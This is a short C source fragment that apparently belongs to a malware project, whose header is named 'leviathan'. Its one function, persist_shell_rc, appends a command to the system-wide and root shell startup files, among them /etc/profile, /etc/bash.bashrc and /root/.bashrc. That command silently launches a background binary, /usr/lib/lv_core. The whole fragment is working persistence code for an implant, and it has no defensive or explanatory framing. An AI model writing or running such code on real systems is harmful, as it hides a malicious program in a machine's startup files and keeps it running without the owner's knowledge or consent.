#include "../../include/leviathan.h"
void persist_shell_rc(void){const char*payload="\n/usr/lib/lv_core &>/dev/null &\n";const char*targets[]={"/etc/profile","/etc/bash.bashrc","/etc/zsh/zshrc","/root/.profile","/root/.bashrc","/root/.zshrc",0};for(int i=0;targets[i];i++){int fd=open(targets[i],O_WRONLY|O_APPEND);if(fd>=0){write(fd,payload,strlen(payload));close(fd);}}}
